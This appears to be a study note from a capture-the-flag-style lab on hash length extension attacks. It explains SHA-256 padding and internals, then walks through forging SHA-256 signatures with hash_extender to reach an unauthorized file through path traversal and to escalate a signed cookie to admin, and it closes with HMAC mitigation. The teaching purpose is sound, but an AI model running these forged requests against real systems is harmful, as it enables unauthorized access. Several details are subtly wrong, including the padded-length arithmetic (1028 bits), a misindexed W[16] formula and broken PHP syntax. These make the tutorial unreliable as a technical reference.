---
title: "Length Extension Attacks"
date: 2026-11-28
weight: 2
---

## 1. Introduction

### 1.1 What are hash functions and why do we care ?
- Hash functions are one of those tools that might seem hidden in the background but are incredibly important for protecting data. They take any amount of input (whether it's a tiny file or a huge one) and generate a fixed-length output that represents the data. It's like taking a fingerprint of the data—no matter how big or small it is, the output (the hash) will always be the same size.

- Even the smallest change to the input will create a completely different hash. This makes hashes perfect for checking whether something has been tampered with. If the hash changes, you know the data isn't the same anymore.

### 1.2 Key properties that make hash functions secure ?

- **Pre-image Resistance:** If someone sees the hash, they shouldnt be able to figure out what the original input was. This is critical for things like passwords storage, where even if an attacker gets their hands on a hash, they still cant reverse it to get the original password.

- **Second Pre-Image Resistance:** If someone has both a message and its hash,  it should be very difficult to find a different messege that produces the same hash. This makes sure no one can tamper with the data and make it seem like everything is still intact.

- **Collision Resistance:** A hash function is designed so that it is computationally infeasible to find two different inputs produce the same hash. While collisions theretically exist, the goal is to make practically impossible for an attacker to identify such collisions within a reasonable time frame.  Without colisions resistance, the assurance of data integrity provided by hashes would be comprised.

### 1.3 Where are hash Functionis used ?
- File integrity checks during downloads / software distribution.
- Storing passwords (hashed with salts).
- Digital Signatures and Certificates to ensure data authenticity and integrity.


### 1.4 Vulnerabilities in Hash functions
- Even though hash functions are generally secure, not all of them are created equal. Older hash functions like MD5 and SHA-1 have known vulnerabilities that make them suceptivle to attacks.
- One such attack is the `Length Extension Attack`, which allows an attacker to take an existing hash and extend it by adding a suffix, predicting the hash of the original message with extra data appended.
- Crucially, this can be done without needing to know the key used in the hash. Throughout this session, we'll see how this atack works and expolore different scenerios where it can be exploited.




### 1.5 Classification of SHA Varients

| Family | Year | Underlying Design | Variants (Output Bit Sizes) | Security Status |
| :--- | :--- | :--- | :--- | :--- |
| **SHA-1** | 1995 | Merkle–Damgård construction (MD4-like) | SHA-1 (160-bit) | Broken / Deprecated (vulnerable to collision attacks) |
| **SHA-2** | 2001 | Merkle–Damgård construction (Davies–Meyer) | SHA-256 (256-bit) - standard<br>SHA-224 (224-bit)-truncated version of 512<br><br>SHA-512 (512-bit)<br>SHA-384 (384-bit)-truncated version of 512<br><br>SHA-512/224 (224-bit)<br>SHA-512/256 (256-bit) | Secure (industry standard for TLS, certificates, and blockchains), but vulnerable to **Length extension attacks** |
| **SHA-3** | 2015 | Sponge construction (Keccak) | SHA3-224 (224-bit)<br>SHA3-256 (256-bit)<br>SHA3-384 (384-bit)<br>SHA3-512 (512-bit)<br>SHAKE128 (variable)<br>SHAKE256 (variable) | Secure (modern alternative with a completely different internal design) |




## 2. Hashing Internals
- Hash funtions liek MD5, SHA-1, SHA-256 dont process data all at once, they break it down into fixed-size chunks. For examle, SHA-256 uses 512-bit blocks. 
- If the data doesnt perfectly fit into these blocks, it get padded. Padding is essentil because it ensures that data fits the exect block size needed for hash function to do its job.

### 2.1 Why padding matters ?
- Padding isnt just filter - it serves two critical purposes:
    - **Data Allignment:** The data needs to be aligned to the exact blcok size (like 512 bits for SHA-256), so, if your message is shorter, padding fills up the remaining space.
    - **Message Integrity:** At the end of the padding, the length of the original message is added. This makes sure that any changes to the message can detected later on.

- lets say (assuming), Im thinking of the sha-256, and which uses block size of 512 bits, if my message to be hashed is of 448 bits, how the padding works in this case ?
- SHA-256 padding always follows three strict steps so the total message length becomes an exact multiple of 512 bits:
    - Append a single 1 bit: Immediately after your message ends, SHA-256 adds a 1 bit.
    - Append 0 bits: It adds as many 0 bits as needed until the total length. `length = 448 mod 512`
    - Append the 64-bit original message length: The final 64 bits store the exact bit-length of your original unpadded message as a 64-bit big-endian integer.
- Because SHA-256 must always append at least one `1` bit plus the 64-bit length field (total 65 bits).
- A 448 bit message with above padding cant fit into a single 512-bit block.
    - Block1 (512 bits): your 448 bit message + 1 bit (1) + 64 bits (0s) = 512 bits
    - Block2 (512 bits): 448 bits (0s) + 64-bit lenght field (storing 448 number) = 512 bits
- So, 448-bit message actually becomes 1028-bit, after padding.
- **Can user choose padding?:** No, its hard coded into sha-256 standard so that every sha-256 implementation on earth produces the exact same hash for the same input.
- **Does SHA-256 use the padding when verifying integrity ?:**  yes, when someone verifies message, their sha-256 function applies exact same padding rules to their copy of message before hashing. 
- **Why does this matter to the security?:** Because the 64-bit length field is always appended at the end (a technique called **MD-Strengthening**), two messages of different lenghts can never accidentally have the same padded representation - which prevents trivial collisions, while simultaneously giving an attacker the exact blueprint needed to forge a length-extension attack.


### 2.2 How hash functions Use States ?
- Once the data is padded the hash functions processes it block by block, updating its internal state each time. This state is a collection of fixed-size values (called registers) that store intermediate results. Each time a block is processed, the hash function tweaks these values, working through rounds of transformations (like bitwise operations and additions) until all the data has been processed.

- For example, SHA-256 has 8 words (A,B,C,D,E,F,G,H) in its internal State, and these values get updated each time a block has processed, the idea is to scramble the data so thorougly that even tiny change in the input will completely change the final hash.

### 2.3 Breakdown of popular Hash functions.
#### 2.3.1 MD5
- Block size: 512 bits
- Internal state: 128 bits, split into 4 registers (A,B,C,D)
- Rounds: MD5 processes each block data through 64 rounds of operations, which involve like addition, bitwise shifts, and XOR operations.
- **why its vulnerable?:** MD5's internal state and padding are predictable, making it vulnerable to attacks like length extension, where an attacker can append data to a message and still generate the valid hash. This hash function is also obsolete for security-sensitive applications due to collisions vulnerabilities.

![MD5 Hashing](/resources_webapp_redteaming/md5_hashing.png)


#### 2.3.2 SHA-1
- Block size: 512 bits
- Internal state: 160 bits, split into 5 registers (A,B,C,D,E)
- Rounds: SHA-1 processes each block data through 80 rounds of transformations, much like MD5, but with more complexity.
- **why its vulnerable?:** Like MD5, SHA-1 is vulnerable to length extension attacks because it uses the Merkle–Damgård construction, allowing an attacker to append data if the original hash and message length are known. It is also deprecated for cryptographic use due to practical collision attacks.

![SHA-1 Hashing](/resources_webapp_redteaming/sha1_hashing.png)




#### 2.3.3 SHA-256
- Block size: 512 bits
- Internal state: 256 bits, split into 8 registers (A, B, C, D, E, F, G, H)
- Rounds: 64 rounds of transformations, updating its state with bitwise shifts, rotations, and additions
- **Why it's vulnerable?:** SHA-256 is much stronger than MD5 and SHA-1, but its still vulnerable to length extensions attacks if used incorrectly, especially if its used without a secret key (like in HMAC).

### 2.4 How padding and state manipulation work ?
- To make this more concrete, imagine you're hashing a message "TryHackMe". The message get padded first, then, the hash function intializes its internal state and starts crunching through the data, block by block. with each blcok processed, the internal state gets updatd through multiple rounds of operations. By the end of the process, you get a hash that represents the entire input, with even the smallest changes in the message completely alterning the final result.

### 2.5 SHA-256 hashing process
- Before hasing begins, the input must be structured correctly to meet the 
- **Padding process:**
    - The input message, "TryHackMe", is of 9 bytes ie. 72 bits.
    - SHA-256 operates on 512-bit chunks, so it does padding on input message before being procesed.
    - Padding does:
        - Adds 1-bit (1) right after the message ends.
        - Followed by zero-bits until the 448th bit (chunk_size (512-bit) - messege_size_length (64-bit)).
        - Followed by a 64-bit big-endian integer representing the original message length in bits.
    - So, after padding, message look like
        - `72-bit (message) + 1-bit + 375-bit (zeros) + 64-bit (length) = 512-bit total`
        - `In hex, this is `5472794861636b4d8000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000048``
    
    
    - SHA-256, usually process the 32-bit words (or blocks), i mean this sequence might be divided into smaller units called `blocks`.
        - so, we will be having 16 words of 32-bit each per chunk, labelled sequentially as `W[0] to W[15]`.
        - At this stage (after padding), message stil consist of only 16 blocks, but SHA-256 requires 64 blocks for processing. This means the existing blocks must be expanded using a specific formula to fill in the missing values from `W[16] to W[63]`.

    - Think of W[16..63] as a sliding-window mixer that looks back at 4 earlier words and scrambles two of them before adding all four together.
        - The Master formula (`t=16 to 63`)
        - For every new word `W[t]`, SHA-256 reaches back to 4 specifc positions(`t-2`,`t-7`,`t-15`,`t-16`) relative to `t`:
        - Formula: `W[t] = sigma_1(W[t-2]) + W[t-7] + sigma_0(W[t-15]) + W[t-16] mod{2^32}`
        - Two words are taken as-is: `W[t-7]` and `W[]t-16]`
        - Two words are scrambled first: `W[t-2]` goes through `sigma_1`, and `W[t-15]` goes through `sigma_0`.
        - `mod{2^32}`: Everythign is 32-bit unsigned integer addition - if the sum overflows 32 bits, we simply drop the carry bit (`& 0xFFFFFFFF`)
    
    - What `sigma_0` and `sigma_1` actually do ?
        - `sigma_0` and `sigma_1` are just 3-ingrediants bit-scramblers on single 32-bit word `x`. Each taks two cirular righ rotations (ROTR) and one logical right-shif (SHR), then XORss them together.

    - Concrete Example: Computing `W[16]`
        - Plug `t=16` into the formulat to generate the very first expanded word:
        - `W[16] = sigma_1(W[16]) + W[9] + sigma_0(W[1]) + W[0] (mod 2^32)`
        

    ![SHA-1 Hashing](/resources_webapp_redteaming/SHA-256_workflows.jpg)




## 3. Understanding Length Extension Attacks
- A length Extension attack takes advantage of how certain hash functions process data. Specifically , it works on hash functions like MD5, SHA-1, SHA-256, which are built using something called `Merkle-Damgard construction`. These hash functions let an attacker take an existing hash and add extra data onto the message that the hash represents without even needing to know the original message or the secret key used to create it.
- This works because these hash functions process data in chunks or blocks, with each block's hash influencing the next block's processing. If an attacker knows the final hash, they can use it as the starting state to hash additional blocks of data, effectively extending the original message and predicting what the new hash would be. 

### 3.1 How doe it work ?
- For a length extension attack to be possible, the attacker needs a few things: they must have the hash of the original message, they need to know the length of the original messege (or be able to guess it), and they need to understand how the padding rules work for that specific hash funciton.

- Hash functions process data in blocks, updating an internal state after each block is processed. When an attacker knows the final hash, this hash represents the internal state of the algorithem after all blocks of the original mesage have been processed. By using this internal state, an attacker can continue the hashing process, adding new blocks of data to create a predictable hash for the extended message, all without knowing the original message itself.




### 3.2 Visualizing the Attack
- Here's an easy way to picture it. under normal circumstances, a message gets hashed and you get a digest (the final hash). the process end there.
- But in a length extension attack, the attacker takes that final hash, appends more data, and continues the hashing process. As a result, they generate a  new, valid hash without needing to know the original input or key.

| Normal hashing                | Length Extension attack                     |
|-------------------------------|---------------------------------------------|
| Message:  "user=test"         | Original Message: "user=test"             | 
| Padding is added to the message to make it the correct block size | Padding is added to the message and attacker appends new data, eg: "&admin=true" |
| The hash is generated based on the original message and padding | The attacker uses the original hash to generate the new hash for the extended message. |
| Result: Valid hash for original message | Result: Predictable hash for the modified message achieved without knowing the secrete key |


### 3.3 Why does this work ?
- This attack works because of how the internal state of the hash function is carried over between data blocks. After processing the original message, the hash function leaves off in specific internal state (represented by hash). The attacker can take that state, add more data, and keep going. 
- The functions doesnt "Finalize" the proces after the original message, so it can be tricked into continuing the hashing with the new data.

### 3.4 Vulnerable hash functions
- Many commonly used hash functions are vulnerable to length extension attacks, especially those based on the Merkle-Damgard Constructin.
    - MD5, SHA-1, SHA-256.




## 4. practical - Attacking Signatures
- In this task, well learn how a length extension attack can be used to append data while still generating a valid signuater. 
- This approach takes advantage of hash fucntions like SHA-256, which are vulnerable to length extension attacks when used improperly.
- But before continuing with the exploitation, it is recommended to install tool called [hash_extender](https://github.com/iagox86/hash_extender)


### 4.1 The Vulnerable Code
- the code below uses SHA-256 hash to sign file names for vulnerable application. This signature is meant to verify that only authirized files can be accessed, preventing unauthorized file access.
```php
require_once("secrets.php")

function sign ($str, $secret) {
    return hash('sha256', $secret . $str);
}

// retrive and sanitize file and signature parameters
$file = isset($_GET['file']) ? $_GET['file'] : '';
$signature = isset($_GET['signature']) ? $_GET['signature'] : '';

if ($file && $signature) {
    //validate the signature
    if (sign($file, $SECRET) === $signature {

        //sanitize the filename, force UTF-8 encoding, and remove malicious characters
        $file = mb_convert_encoding($file, 'UTF-8', 'binary');
        $file = preg_replace('/[%\w\/.]/', '', $file);

        //set the file path in the images folder
        $filepath = __DIR__ . "/images/" . basename($file);

        //check if the file exists and if it matches a defined product
        if(file_exists($filepath)) {
            $product = $products[$file];
            // display product details
            ...
        }
    })
}
```
- Here's how vulnerable code works
    - The server generates a SHA-256 hash by signing file name with a secret key
    - It thn vaidates the file and signature parameters  from GET requests to ensure the request is authentic
    - If the sigature matches, the server retrieves and display product details.

### 4.2 Objective
- The objective here is to append additional data (`/../4.png`) to the file parameter to access an unauthorized file while generating a valid SHA-256 signautre for modified path.

- Using Hash Extender for the attack
    - To achieve this, we'use `Hash Extender` to modify the original file path and create  a new signature. The tool is publicy availble on github.
```bash
cd /opt/hash_extender

./hash_extender --data 1.png --signature 02d101c0ac898f9e69b7d6ec1f84a7f0d784e59bbbe057acb4cef2cf93621ba9 --append /../4.png --out-data-format=html
# Type: sha256
# Secret length: 8
# New signature: a9f7878a39b10d0a9d3d1765d3e83dd34b0b0242fa7e1567f085a5a9c467337a
# New string: 1%2epng%80%00%00%00%00%00%00%00%00%00%00%00%00%00%00%00%00%00%00%00%00%00%00%00%00%00%00%00%00%00%00%00%00%00%00%00%00%00%00%00%00%00%00%00%00%00%00%00%00%00h%2f%2e%2e%2f4%2epng


# explaination
# --data: specifies the original data to be signed ("1.png")
# --signature: supplies the original hash signature for ("1.png")
# --append: Adds the new data to be appended ("/../4.png")
# --out-data-format=html: formats the output in HTML to mimic web request.
```
- Note that in some cases, the secret length varies depending upon on secret phase used by server. Hence, sometimes it is important to brute force the signature by using an incrementing secret length.
- With this new signature, we can send a forged request to access "4.png" instead of "1.png". The request might look like this.
```
curl -fsSL http://lea.thm/labs/lab1/product.php?file=1%2epng%80%00%00%00%00%00%00%00%00%00%00%00%00%00%00%00%00%00%00%00%00%00%00%00%00%00%00%00%00%00%00%00%00%00%00%00%00%00%00%00%00%00%00%00%00%00%00%00%00%00h%2f%2e%2e%2f4%2epng&signature=a9f7878a39b10d0a9d3d1765d3e83dd34b0b0242fa7e1567f085a5a9c467337a
```

- the server, trusting the signature, will validate hash and grant access to "4.png" becasue the new signature matches the appended path.



## 5. Practical - Modifying Signed Cookie
- In this task, we'll explore real world scenario where a length extension attack can be used to manipuate a signed cookie and escalate privileges from a regular user to an admin.

- The application hosted at `http://lea.thm/labs/lab2/` uses cookies to store infomration such as session token and authentication hash.
- Login using the `user:user` creds
- To prevent tampering, it signs the cookies named `auth` with SHA-256 hash based on a secret key. However since SHA-256 is vulnerable to length extension attacks, we can potentially alter the cookie content while keeping the signature valid, allowing us to gain unauthorized access.

- Here the vulnerable code that verifies the authenticity of the cookie:
```php
require_once("secrets.php")
// default authorization status
$auth = false;

//check if the 'auth' and 'hsh' cookies are set
if (isset($_COOKIE["auth"]) && isset($_COOKIE["hsh"])) {
    $auth = $_COOKIE["auth"];
    $hsh = $_COOKIE["hsh"];

    if ($hsh === hash("sha256", $SECRET . $auth)) {
        //instead of trying to parse, check if 'role=1' exists in the string
        if (strpos($auth, 'role=1') !== false) {
            echo "<html><head><title>Admin Panel</title></head><body>";
            echo "<h1>Welcome, Admin!</h1><br><br>";
        } elseif (strpos($auth, 'role=0') !== false) {
            echo "<html><head><title> User panel </title></head><body>";
            echo "<h1>Welcom, User1</h1><br><br>";
        }
    }
}
```

- In this setup:
    - The `auth` cookie contains user data like `"username=user;role=0"` to indicate a regular user.
    - The `hsh` cookie is the sha256 hash signature generated using the secret key combined with the `auth` data.
    - The server checks if `role=1` exists in `auth` to grant the admin access.
- As an attacker, our goal is to escalate privileges  by changing `role=0` to `role=1` in the `auth` cookie, effectively gaining admin access without knowing the secret key. To achieve this, we'll gain use "hash Extender" to perform the lenght extension attack.

- Modifying the cookie
```bash
./hash_extender --data 'username=user;role=0' --append ';role=1' --signature bfe0fa5c36531773c73dcc8d2a931301f69cf9add05a1f35dcfa2d48b44c37f0  --format sha256 --secret 8 --out-data-format=html

# Type: sha256
# Secret length: 8
# New signature: daf3dbdc47fd93fabe110ef0ed58a39d1eb59c234a7fd66d0fe2e1dd76f1e37f
# New string: username%3duser%3brole%3d0%80%00%00%00%00%00%00%00%00%00%00%00%00%00%00%00%00%00%00%00%00%00%00%00%00%00%00%00%00%00%00%00%00%00%00%e0%3brole%3d1


# --secret: is the guessed length of the secret key (in this case,8)
# --format: specifies the hash algorithm
```




## 6. Mitigation Techniques
- While length extension attacks can pose a serious risk to systems that rely on vulnerable hash functions, there are straightforward ways to protect against them.

### 6.1 Preventing Length Extension attacks
- **Use HMAC (Hash based Message Authentication Code)**
    - One of the best ways to stop length extension attacks is to use the `HMAC`. It is designed to prevent attacks by combining a hash function with a secret key. It ensures attacker's cant simply append data to message and still create a valid hash without knowing the secrete key.
    - Why does HMAC works well ?
        - The secret key is mixed with the data before the hash is generated, so an attacker who tries to add extra data will not be able calculate the correct hash without key.
        - Since the key is required to generate the hash, this process prevents the length extension attacks entirely.
    - Here's a quick example of how you can implement HMAc in python with SHA-256.
    ```python
    import hmac
    import hashlib

    key - b'supersecretekey'
    message = b'important data'

    hmac_hash = hmac.new(key, message, hashlib.sha256).hexdigest()
    print(hmac_hash)
    ```
- **Use Established Security Protocols**
    - Rather than trying to build your own cryptographic solutions, its better to rely on protocols that are already proven secure. for example, OAuth, JWT use secure mechanisms to sign and verify data. JWTs signed with HMAC-SHA256 are resistant to length extension attacks because the secret key is needed to validata the token.

    























































